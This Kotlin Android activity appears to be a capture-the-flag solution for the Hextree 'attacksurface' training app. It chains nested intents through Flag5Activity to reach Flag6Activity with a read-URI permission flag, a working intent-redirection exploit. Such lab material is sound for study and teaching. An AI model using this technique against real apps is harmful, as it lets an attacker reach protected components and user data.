package com.example.gghhj

import android.app.Activity
import android.content.Intent
import android.os.Bundle

class Flag6 : Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val intent3 = Intent().apply {
            putExtra("reason","next")
            setClassName("io.hextree.attacksurface",
                "io.hextree.attacksurface.activities.Flag6Activity")
            setFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION)
        }
        val intent2 = Intent().apply {
            putExtra("return", 42)
            putExtra("nextIntent", intent3)
        }
        val intent = Intent().apply { setClassName("io.hextree.attacksurface",
            "io.hextree.attacksurface.activities.Flag5Activity")
            putExtra("android.intent.extra.INTENT",intent2)
        }
        startActivity(intent)
    }}